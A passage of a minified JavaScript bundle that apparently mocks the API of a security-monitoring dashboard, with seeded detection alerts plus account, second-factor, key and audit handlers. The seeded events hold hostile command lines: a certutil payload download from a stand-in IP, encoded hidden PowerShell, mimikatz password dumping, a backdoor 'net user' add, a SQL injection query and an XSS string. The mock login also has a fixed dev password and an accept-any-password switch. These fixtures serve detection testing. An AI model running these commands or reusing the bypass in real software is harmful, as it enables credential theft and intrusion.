"C:\\Users\\m.condori\\Downloads\\factura.docm"`};d({ruleRef:`proc_creation_win_office_spawn_exe_from_users_directory`,events:[g(45,`C:\\Users\\m.condori\\AppData\\Roaming\\update.exe`,`C:\\Users\\m.condori\\AppData\\Roaming\\update.exe`,ie)]}),d({ruleRef:`proc_creation_win_powershell_base64_encoded_cmd`,events:[g(44,`C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe`,`powershell.exe -NoP -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=`,ie)]}),d({ruleRef:`proc_creation_win_certutil_download`,events:[g(43,`C:\\Windows\\System32\\certutil.exe`,`certutil.exe -urlcache -split -f http://203.0.113.77/p.exe C:\\Users\\Public\\p.exe`)]}),d({ruleRef:`proc_creation_win_mshta_susp_execution`,events:[g(42,`C:\\Windows\\System32\\mshta.exe`,`mshta.exe C:\\Users\\Public\\invoice.png`)]}),d({ruleRef:`proc_creation_win_rundll32_susp_activity`,events:[g(41,`C:\\Windows\\System32\\rundll32.exe`,`rundll32.exe url.dll,FileProtocolHandler C:\\Users\\Public\\p.exe`)]}),d({ruleRef:`proc_creation_win_hktl_mimikatz_command_line`,events:[g(40,`C:\\Users\\Public\\m.exe`,`m.exe "privilege::debug" "sekurlsa::logonpasswords" exit`,re,`High`)]}),d({ruleRef:`proc_creation_win_net_user_add`,events:[g(39,`C:\\Windows\\System32\\net.exe`,`net user support2 P@ssw0rd! /add`)],status:`acknowledged`}),d({ruleRef:`proc_creation_win_conhost_legacy_option`,events:[g(38,`C:\\Windows\\System32\\conhost.exe`,`conhost.exe 0xffffffff -ForceV1`,re,`High`)]}),d({ruleRef:`centinela-ssh-bruteforce`,events:Array.from({length:11},(e,t)=>c.sshFailure(l(2880)+t*8e3,`bastion-01`,`root`,`192.0.2.200`)),status:`closed`,resolution:`true_positive`,groupKey:`source.ip=192.0.2.200,host.name=bastion-01`});let ae=Array.from({length:5},(e,t)=>c.web({ts:l(4320)+t*3e3,host:`web-02`,ip:`10.20.9.5`,path:`/`,status:404,ua:`Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.example/book/nse.html)`}));d({ruleRef:`web_susp_useragents`,events:ae,status:`closed`,resolution:`false_positive`,note:`Quarterly internal vulnerability scan.`,count:5}),d({ruleRef:`centinela-web-scanning-burst`,events:ae,status:`closed`,resolution:`false_positive`,groupKey:`source.ip=10.20.9.5,host.name=web-02`}),d({ruleRef:`centinela-sudo-user-not-in-sudoers`,events:[c.auth({ts:l(5760),host:`db-01`,program:`sudo`,text:`intern : user NOT in sudoers ; TTY=pts/1 ; PWD=/home/intern ; USER=root ; COMMAND=/usr/bin/apt install htop`,action:`sudo_not_in_sudoers`,outcome:`failure`,category:`iam`,user:`intern`})],status:`closed`,resolution:`benign`}),d({ruleRef:`web_sql_injection_in_access_logs`,events:[c.web({ts:l(7200),host:`web-02`,ip:`198.51.100.140`,path:`/products`,query:`id=1%20UNION%20SELECT%20version()`,status:500,ua:`sqlmap/1.7`})],status:`closed`,resolution:`true_positive`});for(let[e,t]of[[320,!1],[319,!1],[318,!0]])c.windowsLogon({ts:l(e),host:`WS-0187`,user:`soporte`,ip:`10.20.10.31`,success:t});c.syslogMessage({ts:l(240),host:`db-01`,pid:21450,command:`/usr/local/bin/backup.sh`,peer:`10.20.0.40`});for(let e of[150,149])c.fortigateVpnLoginFail({ts:l(e),host:`fw-01`,user:`soporte`,ip:`203.0.113.77`,peer:`10.20.0.1`});c.journaldSsh({ts:l(120),host:`app-01`,user:`mquispe`,ip:`10.20.0.10`,pid:4120}),c.sysmonLinuxProcess({ts:l(119),host:`app-01`,user:`inventario`,pid:4188,image:`/usr/bin/gzip`,commandLine:`gzip -9 /var/lib/inventario/export/stock.csv`,parentImage:`/usr/bin/bash`,parentCommandLine:`/bin/bash /opt/inventario/bin/export-stock`}),c.m365SigninFailure({ts:l(130),connector:`m365-andes`,user:`ana@example.org`,ip:`203.0.113.88`}),c.mikrotikLoginFail({ts:l(140),host:`rb-01`,user:`admin`,ip:`203.0.113.90`,service:`winbox`,peer:`10.20.0.2`});let oe=l(Nr),se=oe+24*jr+Ar;u.push({alert:{id:Cr(se,r),ruleId:`centinela-host-silent`,ruleTitle:`A host stopped sending events`,ruleType:`system`,level:`medium`,status:`new`,resolution:null,note:null,dedupKey:`centinela-host-silent|${Mr}`,groupKey:Mr,host:Mr,techniques:[`T1685`],tactics:[`defense-impairment`],entities:{ips:[],users:[],hosts:[Mr]},firstSeen:new Date(oe).toISOString(),lastSeen:new Date(se).toISOString(),matchedAt:new Date(se).toISOString(),count:1,author:`Ámbar`,ruleUrl:null,license:`AGPL-3.0-only`,createdAt:new Date(se).toISOString(),updatedAt:new Date(se).toISOString()},eventIds:[]});let ce=[...c.events].sort($r),le=u.sort((e,t)=>ei(e.alert,t.alert));return{attack:i,events:ce,alerts:le.map(e=>e.alert),alertEvents:new Map(le.map(e=>[e.alert.id,e.eventIds])),rules:a.sort(ti),ruleSources:s}}function $r(e,t){return t.ts.localeCompare(e.ts)||t.id.localeCompare(e.id)}function ei(e,t){return t.lastSeen.localeCompare(e.lastSeen)||t.id.localeCompare(e.id)}function ti(e,t){return ee[t.level]-ee[e.level]||e.title.localeCompare(t.title)||e.id.localeCompare(t.id)}function T(e,t,n,r){let i={type:`about:blank`,title:t,status:e,...n?{detail:n}:{},...r?{errors:r}:{}};return y.json(i,{status:e,headers:{"Content-Type":`application/problem+json`}})}function E(e){return T(400,`Bad Request`,`The request is invalid.`,e.issues.map(e=>({path:e.path.join(`.`),message:e.message})))}function D(e){let t=new URL(e.url).searchParams,n={};for(let e of new Set(t.keys())){let r=t.getAll(e);n[e]=r.length>1?r:r[0]??``}return n}async function O(e){try{return await e.json()}catch{return}}var k=`admin`,ni=`centinela-dev`,ri=`000000`,ii={admin:k,analyst:`ana.torres`,viewer:`luis.vega`},ai=`mock-csrf-token`,oi=6e4,si=1440*oi,ci=10,li={analyst:`PATCH /api/alerts/:id.POST /api/alerts/bulk.POST /api/cases.PATCH /api/cases/:id.POST /api/cases/:id/alerts.POST /api/cases/:id/alerts/remove.POST /api/cases/:id/comments.POST /api/cases/:id/close.POST /api/cases/:id/reopen.GET /api/cases/:id/summary.POST /api/cases/:id/summary.GET /api/cases/:id/evidence.POST /api/cases/:id/tasks.PATCH /api/cases/:id/tasks/:taskId.POST /api/cases/:id/runs.POST /api/cases/:id/runs/:runId/approve.POST /api/cases/:id/runs/:runId/reject.POST /api/searches.DELETE /api/searches/:id.GET /api/events/export.POST /api/ingest/upload.POST /api/archive/restore.POST /api/archive/release.GET /api/rules/new.POST /api/rules/check.POST /api/rules/try.POST /api/rules.PATCH /api/rules/:id.PUT /api/rules/:id.DELETE /api/rules/:id.POST /api/rules/:id/hunt.POST /api/rules/:id/hunt/stop.POST /api/exceptions.POST /api/exceptions/reach.PATCH /api/exceptions/:id.POST /api/exceptions/:id/end.PATCH /api/entities/:kind/:name.GET /api/inventory.POST /api/inventory.POST /api/indicators/lists.PATCH /api/indicators/lists/:id.DELETE /api/indicators/lists/:id.POST /api/indicators/lists/:id/file`.split(`.`),admin:`GET /api/accounts.POST /api/accounts.PATCH /api/accounts/:id.POST /api/accounts/:id/password.POST /api/accounts/:id/second-factor/off.GET /api/keys.POST /api/keys/:id/revoke.GET /api/tokens.POST /api/tokens.POST /api/tokens/:id/revoke.GET /api/audit.GET /api/audit/check.POST /api/audit/check.POST /api/audit/accept.POST /api/hosts.PATCH /api/hosts/:name.DELETE /api/hosts/:name.POST /api/devices.PATCH /api/devices/:name.DELETE /api/devices/:name.POST /api/connectors.PATCH /api/connectors/:id.DELETE /api/connectors/:id.POST /api/connectors/:id/test.POST /api/destinations.PATCH /api/destinations/:id.DELETE /api/destinations/:id.POST /api/destinations/:id/test.POST /api/actions.PATCH /api/actions/:id.DELETE /api/actions/:id.POST /api/actions/:id/test`.split(`.`)},ui=e=>`01930f6e-8a4b-7c2d-9e1f-acc0${e.toString(16).padStart(8,`0`)}`;function di(e){return Array.from({length:4},(t,n)=>((e*7919+n*104729+4e4)%1048576).toString(32).padStart(4,`x`).slice(-4)).join(`-`)}function fi(e,t){return{account:{id:ui(e),name:``,role:`analyst`,origin:`dashboard`,secondFactor:!1,temporaryUntil:null,createdAt:new Date(Date.now()-30*si).toISOString(),createdBy:k,lastSignInAt:null,disabledAt:null,...t},password:ni,codes:t.secondFactor?[di(1),di(2),di(3)]:[]}}function pi(){let e=e=>new Date(Date.now()-e).toISOString();return{signedIn:ui(1),secondFactorFor:[],passkeysOffered:!1,provider:null,anyPassword:!1,made:10,people:[fi(1,{username:k,role:`admin`,origin:`configuration`,createdBy:null,createdAt:e(40*si),lastSignInAt:e(5*oi)}),fi(2,{username:ii.analyst,name:`Ana Torres`,secondFactor:!0,lastSignInAt:e(130*oi)}),fi(3,{username:ii.viewer,name:`Luis Vega`,role:`viewer`,lastSignInAt:e(3*si)}),fi(4,{username:`marta.rios`,name:`Marta Ríos`,createdAt:e(2*si),temporaryUntil:new Date(Date.now()+5*si).toISOString()}),fi(5,{username:`night.shift`,name:Zr(`Contractor`,w.script),disabledAt:e(9*si),lastSignInAt:e(12*si)})]}}var A=pi(),mi=()=>A.provider;function hi(){A.anyPassword=!0}var gi=(e,t)=>e.toLowerCase()===t.toLowerCase(),_i=e=>A.people.find(({account:t})=>gi(t.username,e)),vi=()=>A.people.find(({account:e})=>e.id===A.signedIn);function yi({account:e,codes:t}){let n=A.secondFactorFor.includes(e.role);return{id:e.id,username:e.username,name:e.name,role:e.role,origin:e.origin,secondFactor:e.secondFactor,secondFactorRequired:n,recoveryCodes:t.length,pending:e.temporaryUntil===null?n&&!e.secondFactor?`second-factor`:null:`password`,expiresAt:new Date(Date.now()+720*oi).toISOString()}}function bi(e){let t=e===null?void 0:_i(e);if(e!==null&&t===void 0)throw Error(`no account ${e}`);return A.signedIn=t?.account.id??null,t===void 0?null:yi(t)}function xi(){let e=vi();return e===void 0?null:yi(e)}var Si=(e=!1)=>A.people.map(({account:e})=>e).filter(t=>e||t.disabledAt===null&&t.role!==`viewer`).map(({id:e,username:t,name:n})=>({id:e,username:t,name:n})),j=()=>vi()!==void 0,M=()=>vi()?.account.username??`admin`,Ci=()=>T(401,`Unauthorized`,`Sign in to continue`),N=(e,t,n)=>T(e,`Refused`,n,[{path:t,message:n}]),P=e=>T(409,`Conflict`,`The account cannot be changed so`,[{path:e,message:e}]),wi=v.all(`/api/*`,({request:e})=>{let t=vi();if(t===void 0)return;let n=new URL(e.url),{pending:r}=yi(t);if(r!==null&&!n.pathname.startsWith(`/api/auth/`))return N(403,r,`the account cannot do anything else yet`);for(let r of[`analyst`,`admin`])if(!wt(t.account.role,r))for(let t of li[r]){let[i,a=``]=t.split(` `);if(i===e.method&&Bt(n,a).matches)return N(403,`role`,`needs ${r}`)}});function Ti(e,{account:t},n){let r=e=>N(400,e,`Choose another password`);return e.length<12?r(`too-short`):e===n?r(`same`):e.toLowerCase().includes(t.username.toLowerCase())?r(`has-username`):new Set(e).size<5?r(`repeated`):void 0}async function Ei(e,t,n){let r=vi();if(r===void 0)return Ci();let i=t.safeParse(await O(e));return i.success?n(r,i.data):E(i.error)}var Di=(e,t)=>A.anyPassword||t===e.password,Oi=()=>N(403,`password-wrong`,`That is not your password`);function ki(e,t){let n=t.replace(/[\s-]/g,``);if(/^\d{6}$/.test(n))return n!==ri;let r=e.codes.filter(e=>e!==t.trim().toLowerCase()),i=r.length<e.codes.length;return e.codes=r,i}var Ai=(e,t,n)=>Ei(e,t,(e,t)=>{if(!Di(e,t.password))return Oi();if(e.account.secondFactor&&!A.anyPassword){if(t.code===void 0)return N(403,`code-needed`,`A code is needed`);if(!ki(e,t.code))return N(403,`code-wrong`,`The code is not right`)}return n(e.account,t)});function ji(e,t){let n=(t,n)=>e({actor:M(),action:t,target:n?.id??null,details:n?{username:n.username}:{}}),r=e=>(A.made+=ci,e.codes=Array.from({length:ci},(e,t)=>di(A.made+t)),{codes:e.codes}),i=(e,t)=>{if(!j())return Ci();let n=A.people.find(({account:t})=>t.id===e.id);return n===void 0?T(404,`Not Found`,`Account not found`):t(n)},a=e=>(A.made+=1,e.password=di(A.made*31),e.account.temporaryUntil=new Date(Date.now()+7*si).toISOString(),e.password);return[v.get(`/api/auth/me`,()=>{let e=vi();return e===void 0?Ci():y.json(yi(e))}),v.get(`/api/auth/setup`,()=>{let e={needed:A.people.length===0,passkeys:A.passkeysOffered,provider:A.provider?.name??null};return y.json(e)}),v.post(`/api/auth/setup`,async({request:e})=>{let t=(e,t)=>N(e,t,t);if(A.people.length>0)return t(409,`setup-done`);let n=Qe.safeParse(await O(e));if(!n.success)return E(n.error);let{code:r,username:i,name:a,password:o}=n.data;if(r!==`the-code-of-the-installer`)return t(403,`setup-code`);let s=Ti(o,{account:{username:i}},``);if(s)return s;let c=fi(1,{username:i,name:a,role:`admin`,createdBy:null});return c.password=o,A.people=[c],A.signedIn=c.account.id,document.cookie=`${Ae}=${ai}; Path=/; Secure; SameSite=Strict`,y.json(yi(c),{status:201})}),v.post(`/api/auth/login`,async({request:t})=>{let r=ut.safeParse(await O(t));if(!r.success)return E(r.error);let{username:i,password:a,code:o}=r.data,s=t=>e({actor:i,action:`auth.login_failed`,target:null,details:t===void 0?{}:{reason:t}}),c=_i(i)??(A.anyPassword?_i(`admin`):void 0);if(!c||c.account.disabledAt!==null||!Di(c,a))return s(),T(401,`Unauthorized`,`Wrong user name or password`);let{account:l}=c;if(l.temporaryUntil!==null&&Date.parse(l.temporaryUntil)<Date.now())return s(`temporary-expired`),N(401,`temporary-expired`,`The temporary password has expired`);if(l.secondFactor&&!A.anyPassword){if(o===void 0)return N(401,`code-needed`,`A code is needed`);if(!ki(c,o))return s(`code-wrong`),N(401,`code-wrong`,`The code is not right`)}return A.signedIn=l.id,l.lastSignInAt=new Date().toISOString(),n(`auth.login`),document.cookie=`${Ae}=${ai}; Path=/; Secure; SameSite=Strict`,y.json(yi(c))}),v.post(`/api/auth/logout`,()=>j()?(n(`auth.logout`),A.signedIn=null,new y(null,{status:204})):Ci()),v.post(`/api/auth/password`,({request:e})=>Ei(e,kt,(e,{current:r,password:i})=>e.account.origin===`configuration`?P(`configuration`):Di(e,r)?Ti(i,e,r)||(e.password=i,e.account.temporaryUntil=null,t(e.account.username,`password`),n(`auth.password`),y.json(yi(e))):Oi())),v.post(`/api/auth/second-factor/draft`,({request:e})=>Ai(e,mt,e=>{let t=`JBSWY3DPEHPK3PXPJBSWY3DPEHPK3PXP`,n=`Ambar:${encodeURIComponent(e.username)}`,r=new URLSearchParams({secret:t,issuer:`Ambar`}).toString(),i={secret:t.replace(/(.{4})(?=.)/g,`$1 `),uri:`otpauth://totp/${n}?${r.replaceAll(`+`,`%20`)}`,draft:`draft-of-${e.id}`};return y.json(i)})),v.post(`/api/auth/second-factor`,({request:e})=>Ei(e,dt,(e,{draft:i,code:a})=>{let o=a.replace(/[\s-]/g,``),s=/^\d{6}$/.test(o)&&o!==`000000`;return i!==`draft-of-${e.account.id}`||!s?N(400,`code-wrong`,`The code is not right`):(e.account.secondFactor||t(e.account.username,`revoked`),e.account.secondFactor=!0,n(`auth.second_factor_on`),y.json(r(e)))})),v.post(`/api/auth/second-factor/off`,({request:e})=>Ei(e,yt,(e,{password:t,code:r})=>A.secondFactorFor.includes(e.account.role)?P(`second-factor-required`):Di(e,t)?ki(e,r)?(e.account.secondFactor=!1,e.codes=[],n(`auth.second_factor_off`),new y(null,{status:204})):N(403,`code-wrong`,`The code is not right`):Oi())),v.post(`/api/auth/recovery-codes`,({request:e})=>Ai(e,mt,({username:e})=>{let t=_i(e);return t===void 0?Ci():(n(`auth.recovery_codes`),y.json(r(t)))})),v.get(`/api/accounts`,()=>{if(!j())return Ci();let e=A.people.map(({account:e})=>e);return y.json({items:e.toSorted((e,t)=>Number(e.disabledAt!==null)-Number(t.disabledAt!==null)||e.username.localeCompare(t.username,`en`))})}),v.post(`/api/accounts`,async({request:e})=>{if(!j())return Ci();let t=oe.safeParse(await O(e));if(!t.success)return E(t.error);if(_i(t.data.username))return P(`username-taken`);A.made+=1;let r=fi(A.made,{...t.data,createdAt:new Date().toISOString(),createdBy:M()}),i=a(r);return A.people.push(r),n(`account.create`,r.account),y.json({account:r.account,temporaryPassword:i},{status:201})}),v.patch(`/api/accounts/:id`,async({params:e,request:r})=>{let a=ze.safeParse(await O(r));if(!a.success)return E(a.error);let{name:o,role:s,disabled:c}=a.data;return i(e,({account:e})=>{if(s!==void 0||c!==void 0){if(e.id===A.signedIn)return P(`own-account`);if(e.origin===`configuration`)return P(`configuration`)}return o!==void 0&&(e.name=o),s!==void 0&&(e.role=s),c!==void 0&&(e.disabledAt=c?new Date().toISOString():null),c&&t(e.username,`revoked`),n(`account.update`,e),y.json(e)})}),v.post(`/api/accounts/:id/password`,({params:e})=>i(e,e=>{if(e.account.id===A.signedIn)return P(`own-account`);if(e.account.origin===`configuration`)return P(`configuration`);let r=a(e);return t(e.account.username,`password`),n(`account.password`,e.account),y.json({account:e.account,temporaryPassword:r})})),v.post(`/api/accounts/:id/second-factor/off`,({params:e})=>i(e,e=>e.account.id===A.signedIn?P(`own-account`):(e.account.secondFactor=!1,e.codes=[],n(`account.second_factor_off`,e.account),y.json(e.account))))]}var Mi=864e5,Ni=e=>`01930f6e-8a4b-7c2d-9e1f-ab5e${e.toString(16).padStart(8,`0`)}`;function Pi(){let e=e=>new Date(Date.now()+e*Mi).toISOString(),t=(e,t)=>({id:Ni(e),...t});return{made:10,keys:[t(1,{name:`Weekly report`,prefix:`amb_V2Vla2x5`,username:k,role:`viewer`,createdAt:e(-20),expiresAt:e(70),lastUsedAt:e(-.2),ended:null}),t(2,{name:`Ticketing`,prefix:`amb_VGlja2V0`,username:ii.analyst,role:`analyst`,createdAt:e(-60),expiresAt:e(120),lastUsedAt:e(-.01),ended:null}),t(3,{name:`First try`,prefix:`amb_Rmlyc3Qg`,username:k,role:`analyst`,createdAt:e(-31),expiresAt:e(-1),lastUsedAt:null,ended:`expired`})]}}var Fi=Pi();function Ii(e,t){for(let n of Fi.keys)n.username===e&&n.ended===null&&(n.ended=t)}function Li(e){let t=()=>T(401,`Unauthorized`,`Sign in to continue`),n=e=>j()?y.json({items:e}):t(),r=(n,r)=>{if(!j())return t();let i=r.find(e=>e.id===n);if(i===void 0)return T(404,`Not Found`,`Key not found`);if(i.ended===null){i.ended=`revoked`;let{name:t,prefix:n,username:r}=i,a={name:t,prefix:n,username:r};e({actor:M(),action:`key.revoke`,target:i.id,details:a})}return y.json(i)},i=()=>Fi.keys.filter(({username:e})=>e===M());return[v.get(`/api/auth/keys`,()=>n(i())),v.get(`/api/keys`,()=>n(Fi.keys)),v.post(`/api/auth/keys/:id/revoke`,({params:e})=>r(e.id,i())),v.post(`/api/keys/:id/revoke`,({params:e})=>r(e.id,Fi.keys)),v.post(`/api/auth/keys`,({request:t})=>Ai(t,me,(t,{name:n,role:r,days:a})=>{if(!wt(t.role,r))return N(403,`role`,`more than its account`);if(i().filter(({ended:e})=>e===null).length>=10)return P(`too-many-keys`);Fi.made+=1;let o=`amb_mock${Fi.made.toString(16).padStart(39,`0`)}`,s={id:Ni(Fi.made),name:n,prefix:o.slice(0,12),username:t.username,role:r,createdAt:new Date().toISOString(),expiresAt:new Date(Date.now()+a*Mi).toISOString(),lastUsedAt:null,ended:null};Fi.keys.unshift(s);let c={name:n,prefix:s.prefix,role:r,expiresAt:s.expiresAt};e({actor:t.username,action:`key.create`,target:s.id,details:c});let l={key:s,secret:o};return y.json(l,{status:201})}))]}var Ri=`bW9jay1jaGFsbGVuZ2U`,zi=`https://id.example/authorize?state=1`,Bi=6e4,Vi=1440*Bi,Hi=e=>`01930f6e-8a4b-7c2d-9e1f-ab5f${e.toString(16).padStart(8,`0`)}`,Ui=e=>({...e,origin:window.location.origin}),Wi=`Mozilla/5.0 (iPhone; CPU iPhone OS 26_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/26.1 Mobile/15E148 Safari/604.1`,Gi=`Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:145.0) Gecko/20100101 Firefox/145.0`;function Ki(){let e=e=>new Date(Date.now()-e).toISOString(),t=(e,t)=>({id:Hi(e),expiresAt:new Date(Date.now()+720*Bi).toISOString(),...t});return{made:10,passkeys:[{username:k,credentialId:`b2ZmaWNlLWxhcHRvcA`,passkey:{id:Hi(1),name:`Office laptop`,synced:!1,createdAt:e(20*Vi),lastUsedAt:e(Vi)}}],sessions:[t(2,{current:!0,signedInWith:`password`,ip:`192.0.2.20`,userAgent:navigator.userAgent,createdAt:e(5*Bi),lastSeenAt:e(0)}),t(3,{current:!1,signedInWith:`passkey`,ip:`198.51.100.44`,userAgent:Wi,createdAt:e(300*Bi),lastSeenAt:e(40*Bi)}),t(4,{current:!1,signedInWith:`password`,ip:`192.0.2.31`,userAgent:Gi,createdAt:e(540*Bi),lastSeenAt:e(90*Bi)})]}}var F=Ki();function qi(e){F.passkeys=F.passkeys.filter(t=>t.username!==e),F.sessions=F.sessions.filter(({current:e})=>e)}function Ji(e){let t=()=>T(401,`Unauthorized`,`Sign in to continue`),n=()=>F.passkeys.filter(({username:e})=>e===M()),r=e=>j()?y.json({items:e}):t(),i=t=>{let n=F.sessions.filter(e=>e.current||t!==void 0&&e.id!==t),r=F.sessions.length-n.length;if(F.sessions=n,r>0){let t={sessions:r};e({actor:M(),action:`auth.sessions_end`,target:null,details:t})}return r};return[v.post(`/api/auth/login/passkey/challenge`,()=>y.json({challenge:Ri})),v.post(`/api/auth/login/passkey`,async({request:t})=>{let n=c.safeParse(await O(t));if(!n.success)return E(n.error);let r=F.passkeys.find(e=>e.credentialId===n.data.credentialId);if(r===void 0)return N(401,`passkey-unknown`,`It opens no account`);let{name:i}=r.passkey,a=bi(r.username);return e({actor:M(),action:`auth.login`,target:null,details:{passkey:i}}),y.json(a)}),v.get(`/api/auth/passkeys`,()=>r(n().map(({passkey:e})=>Ui(e)))),v.post(`/api/auth/passkeys/draft`,({request:e})=>Ai(e,We,({id:e,username:t,name:r})=>{let i={challenge:Ri,user:{id:btoa(e).replace(/=+$/,``),name:t,displayName:r||t},exclude:n().map(({credentialId:e})=>e)};return y.json(i)})),v.post(`/api/auth/passkeys`,async({request:r})=>{if(!j())return t();let i=It.safeParse(await O(r));if(!i.success)return E(i.error);if(n().length>=10)return P(`too-many-passkeys`);F.made+=1;let{name:a,credentialId:o}=i.data,s={id:Hi(F.made),name:a,synced:!0,createdAt:new Date().toISOString(),lastUsedAt:null};F.passkeys.unshift({username:M(),credentialId:o,passkey:s});let c={name:a,address:window.location.origin,synced:s.synced};return e({actor:M(),action:`auth.passkey_add`,target:s.id,details:c}),y.json(Ui(s),{status:201})}),v.delete(`/api/auth/passkeys/:id`,({params:r})=>{if(!j())return t();let i=n().find(({passkey:e})=>e.id===r.id);if(i===void 0)return T(404,`Not Found`,`Passkey not found`);F.passkeys=F.passkeys.filter(e=>e!==i);let{id:a,name:o}=i.passkey;return e({actor:M(),action:`auth.passkey_remove`,target:a,details:{name:o}}),new y(null,{status:204})}),v.get(`/api/auth/provider`,()=>{if(!j())return t();let e=mi(),n=e?.linked[M()],r={provider:e&&{name:e.name,linked:n===void 0?null:{shownAs:n,since:new Date(Date.now()-3*Vi).toISOString(),lastUsedAt:new Date(Date.now()-90*Bi).toISOString()}}};return y.json(r)}),v.post(`/api/auth/provider/link`,({request:e})=>Ai(e,Ye,()=>y.json({url:zi}))),v.delete(`/api/auth/provider`,()=>{if(!j())return t();let n=mi(),r=M(),i=n?.linked[r];return n===null||i===void 0?T(404,`Not Found`,`This account is not connected`):(n.linked=Object.fromEntries(Object.entries(n.linked).filter(([e])=>e!==r)),e({actor:r,action:`auth.provider_unlink`,target:null,details:{provider:n.name,as:i}}),new y(null,{status:204}))}),v.post(`/api/auth/login/provider/code`,async({request:e})=>{let t=Ke.safeParse(await O(e));if(!t.success)return E(t.error);if(t.data.code===`000000`)return N(401,`code-wrong`,`The code is not right`);let[n]=Object.keys(mi()?.linked??{});return n===void 0?N(401,`provider-late`,`It took too long`):y.json(bi(n))}),v.get(`/api/auth/sessions`,()=>r(F.sessions)),v.post(`/api/auth/sessions/end-others`,()=>j()?y.json({ended:i()}):t()),v.post(`/api/auth/sessions/:id/end`,({params:e})=>j()?i(String(e.id))===0?T(404,`Not Found`,`Session not found`):new y(null,{status:204}):t())]}function Yi(e,t){return e.toString(16).padStart(t,`0`)}function Xi(e){return`01930f6e-8a4b-7c2d-9e1f-${Yi(e,12)}`}function Zi(){let e=e=>new Date(Date.now()-e*6e4).toISOString();return{nextId:100,records:{at:e(180),entries:1284,since:e(43200),found:[],total:0,otherSecret:!1},tokens:[{id:Xi(1),label:`web-01 log shipper`,prefix:`cnt_Q2VudGlu`,sources:[`nginx_access`,`linux_auth`],hosts:[`web-01`],createdAt:e(4320),lastUsedAt:e(2),revokedAt:null},{id:Xi(2),label:`old bastion agent`,prefix:`cnt_b2xkYWdl`,sources:[],hosts:[],createdAt:e(43200),lastUsedAt:e(14400),revokedAt:e(10080)}],audit:[{id:Xi(10),at:e(5),actor:k,action:`auth.login`,target:null,ip:`192.0.2.10`,details:{}},{id:Xi(11),at:e(60),actor:`<script>alert(1)<\/script>`,action:`auth.login_failed`,target:null,ip:`203.0.113.66`,details:{}}]}}var I=Zi(),Qi=()=>T(401,`Unauthorized`,`Sign in to continue`);function $i(e,t={}){I.records={...I.records,found:e.slice(0,20),total:e.length,...t}}var L=e=>{I.nextId+=1,I.audit.unshift({...e,id:Xi(I.nextId),at:new Date().toISOString(),ip:`127.0.0.1`})};function ea(e){I.nextId+=1;let t=`cnt_mock${Yi(I.nextId,39)}`,n={id:Xi(I.nextId),label:e.label,prefix:t.slice(0,12),sources:e.sources,hosts:e.hosts,createdAt:new Date().toISOString(),lastUsedAt:null,revokedAt:null};return I.tokens.unshift(n),L({actor:M(),action:`token.create`,target:n.id,details:{label:n.label,sources:n.sources,hosts:n.hosts}}),{token:n,secret:t}}function ta(e){for(let t of I.tokens)t.label===e&&t.lastUsedAt===null&&t.revokedAt===null&&(t.revokedAt=new Date().toISOString(),L({actor:M(),action:`token.revoke`,target:t.id,details:{label:e}}))}function na(){return[...ji(L,(e,t)=>{Ii(e,t),qi(e)}),...Ji(L),...Li(L),v.get(`/api/tokens`,()=>j()?y.json({items:I.tokens}):Qi()),v.post(`/api/tokens`,async({request:e})=>{if(!j())return Qi();let t=nt.safeParse(await O(e));return t.success?y.json(ea(t.data),{status:201}):E(t.error)}),v.post(`/api/tokens/:id/revoke`,({params:e})=>{if(!j())return Qi();let t=I.tokens.find(t=>t.id===e.id);return t?(t.revokedAt||(t.revokedAt=new Date().toISOString(),L({actor:M(),action:`token.revoke`,target:t.id,details:{label:t.label}})),y.json(t)):T(404,`Not Found`,`Token not found`)}),v.get(`/api/audit`,({request:e})=>{if(!j())return Qi();let t=new URL(e.url).searchParams.get(`action`),n=t?t.split(`,`):void 0,r=I.audit.filter(e=>!n||n.includes(e.action));return y.json({items:r,nextCursor:null})}),v.get(`/api/audit/check`,()=>j()?y.json(I.records):Qi()),v.post(`/api/audit/check`,()=>j()?(I.records={...I.records,at:new Date().toISOString()},y.json(I.records)):Qi()),v.post(`/api/audit/accept`,async({request:e})=>{if(!j())return Qi();let t=fe.safeParse(await O(e));return t.success?I.records.total===0?T(409,`Conflict`,`Everything is as it was written`):(L({actor:M(),action:`audit.accept`,target:null,details:{reason:t.data.reason}}),$i([],{at:new Date().toISOString(),otherSecret:!1}),y.json(I.records)):E(t.error)})]}var ra=864e5,ia={from:70,to:41},aa=e=>new Date(Date.now()-e*ra).toISOString().slice(0,10),R={enabled:!0,problem:null,days:Array.from({length:ia.from-ia.to+1},(e,t)=>{let n=41200+t*7919%9e3;return{day:aa(ia.from-t),events:n,bytes:n*62,storedBytes:n*1100,state:`archived`,until:null,problem:null}})},oa=({from:e=``,to:t=`9`})=>({day:n})=>n>=e&&n<=t;function sa(e,t){let n=oa(e);return R={...R,days:R.days.map(e=>n(e)?t(e):e)},R.days.filter(n).length}var ca=e=>y.json({...R,days:R.days.filter(oa(e))});function la(){let e=R.days.filter(({state:e})=>e===`waiting`).at(-1)?.day;sa({},t=>t.day===e?{...t,state:`restored`}:t.state===`restored`&&Date.parse(t.until??``)<=Date.now()?{...t,state:`archived`,until:null}:t)}function ua(){return[v.get(`/api/archive`,({request:e})=>{let t=ke.safeParse(D(e));if(!t.success)return E(t.error);let n=ca(t.data);return la(),n}),v.post(`/api/archive/restore`,async({request:e})=>{let t=je.safeParse(await O(e));if(!t.success)return E(t.error);let{keepDays:n,...r}=t.data;if(!R.enabled)return T(409,`Conflict`,`The server keeps no archive`);let i=new Date(Date.now()+n*ra).toISOString(),a=sa(r,e=>({...e,state:e.state===`restored`?`restored`:`waiting`,until:i,problem:null}));return a===0?T(404,`Not Found`,`No day of that range is in the archive`):(L({actor:M(),action:`events.restore`,target:null,details:{...r,days:a,keepDays:n}}),new y(ca(r).body,{status:202,headers:{"content-type":`application/json`}}))}),v.post(`/api/archive/release`,async({request:e})=>{let t=Te.safeParse(await O(e));if(!t.success)return E(t.error);let n=new Date().toISOString(),r=R.days.filter(oa(t.data)).filter(({state:e})=>e!==`archived`);return sa(t.data,e=>e.state===`restored`?{...e,until:n}:{...e,state:`archived`,until:null,problem:null}),r.length>0&&L({actor:M(),action:`events.release`,target:null,details:{...t.data,days:r.length}}),ca(t.data)})]}var da=new Set([`clamav`,`guacamole`,`vsftpd`]),fa=({logsource:e,supported:t})=>t&&e?.service!==void 